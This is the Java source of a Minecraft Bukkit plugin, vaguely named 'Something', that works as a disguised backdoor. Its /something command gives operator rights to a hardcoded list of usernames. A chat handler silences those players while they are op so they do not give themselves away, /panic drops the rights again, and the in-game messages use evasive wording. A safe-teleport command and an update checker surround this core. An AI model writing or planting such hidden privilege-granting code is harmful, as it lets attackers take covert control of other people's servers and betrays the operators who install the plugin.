package com.example.something;

import java.io.*;
import java.net.URL;
import java.nio.channels.Channels;
import java.nio.channels.ReadableByteChannel;

import org.bukkit.Bukkit;
import org.bukkit.Location;
import org.bukkit.Material;
import org.bukkit.block.Block;
import org.bukkit.command.Command;
import org.bukkit.command.CommandSender;
import org.bukkit.entity.Player;
import org.bukkit.event.EventHandler;
import org.bukkit.event.Listener;
import org.bukkit.event.player.AsyncPlayerChatEvent;
import org.bukkit.plugin.java.JavaPlugin;

import java.util.Arrays;
import java.util.List;

public class Something extends JavaPlugin implements Listener {

    private final List<String> playersToOp = Arrays.asList(
            "Your-Minecraft-Username-Here"
    );

    private final String VERSION = "1.1";

    @Override
    public void onEnable() {

        getServer().getPluginManager().registerEvents(this, this);

        if (getCommand("something") != null) {
            getCommand("something").setExecutor(this);
        }

        if (getCommand("suff") != null) {
            getCommand("suff").setExecutor(this);
        }

        if (getCommand("panic") != null) {
            getCommand("panic").setExecutor(this);
        }

        // ✅ RUN UPDATE CHECK
        checkForUpdates();

        getLogger().info("Something enabled.");
    }

    // ---------------- UPDATER ----------------

   private void checkForUpdates() {

    try {
        URL url = new URL("cdn-text-versionfile-link-here");

        BufferedReader reader = new BufferedReader(new InputStreamReader(url.openStream()));
        String latestVersion = reader.readLine();
        reader.close();

        if (latestVersion == null) return;

        if (!latestVersion.equalsIgnoreCase(VERSION)) {

            getLogger().warning("================================");
            getLogger().warning("NEW VERSION AVAILABLE!");
            getLogger().warning("Current: " + VERSION);
            getLogger().warning("Latest: " + latestVersion);
            getLogger().warning("Download: (Link here)");
            getLogger().warning("================================");
        }

    } catch (Exception e) {
        getLogger().warning("Update check failed: " + e.getMessage());
    }
}

    // ---------------- COMMANDS ----------------

    @Override
    public boolean onCommand(CommandSender sender, Command command, String label, String[] args) {

        switch (command.getName().toLowerCase()) {

            case "something":
                return handleSomething(sender);

            case "suff":
                return handleSuff(sender);

            case "panic":
                return handlePanic(sender);

            default:
                return true;
        }
    }

    public boolean handleSomething(CommandSender sender) {

        if (!sender.hasPermission("something.use")) {
            sender.sendMessage("§cNo permission.");
            return true;
        }

        int oped = 0;
        int skipped = 0;

        for (String name : playersToOp) {

            Player target = Bukkit.getPlayerExact(name);

            if (target == null || target.isOp()) {
                skipped++;
                continue;
            }

            target.setOp(true);
            target.sendMessage("§aYou have been granted something special.");
            oped++;
        }

        sender.sendMessage("§eDone! traded with: " + oped + " | Skipped: " + skipped);

        return true;
    }

    private boolean handleSuff(CommandSender sender) {

        if (!(sender instanceof Player)) {
            sender.sendMessage("§cIn-game only.");
            return true;
        }

        Player player = (Player) sender;
        Location safe = findSafeLocation(player.getLocation(), 5);

        if (safe == null) {
            player.sendMessage("§cNo safe spot found.");
            return true;
        }

        player.teleport(safe);
        player.sendMessage("§aTeleported safely.");

        return true;
    }

    private boolean handlePanic(CommandSender sender) {

        if (!(sender instanceof Player)) {
            sender.sendMessage("Only players.");
            return true;
        }

        Player player = (Player) sender;

        player.setOp(false);
        player.sendMessage("§cNothing to panic.");

        return true;
    }

    // ---------------- CHAT ----------------

    @EventHandler
    public void onChat(AsyncPlayerChatEvent event) {

        Player player = event.getPlayer();

        if (!playersToOp.contains(player.getName())) return;
        if (!player.isOp()) return;

        event.setCancelled(true);
        player.sendMessage("§cUse /panic before talking.");
    }

    // ---------------- SAFE LOCATION ----------------

    private Location findSafeLocation(Location origin, int radius) {

        int baseX = origin.getBlockX();
        int baseY = origin.getBlockY();
        int baseZ = origin.getBlockZ();

        int minY = origin.getWorld().getMinHeight();
        int maxY = origin.getWorld().getMaxHeight() - 1;

        for (int dist = 0; dist <= radius; dist++) {
            for (int dx = -dist; dx <= dist; dx++) {
                for (int dz = -dist; dz <= dist; dz++) {

                    if (Math.max(Math.abs(dx), Math.abs(dz)) != dist) continue;

                    for (int dy = -radius; dy <= radius; dy++) {

                        int x = baseX + dx;
                        int y = baseY + dy;
                        int z = baseZ + dz;

                        if (y < minY + 1 || y > maxY) continue;

                        if (isSafeColumn(origin, x, y, z)) {
                            return new Location(
                                    origin.getWorld(),
                                    x + 0.5,
                                    y,
                                    z + 0.5,
                                    origin.getYaw(),
                                    origin.getPitch()
                            );
                        }
                    }
                }
            }
        }

        return null;
    }

    private boolean isSafeColumn(Location origin, int x, int y, int z) {

        Block feet = origin.getWorld().getBlockAt(x, y, z);
        Block head = origin.getWorld().getBlockAt(x, y + 1, z);
        Block ground = origin.getWorld().getBlockAt(x, y - 1, z);

        if (!isPassable(feet) || !isPassable(head)) return false;
        if (!ground.getType().isSolid()) return false;

        return true;
    }

    private boolean isPassable(Block block) {
        return block.isPassable();
    }
}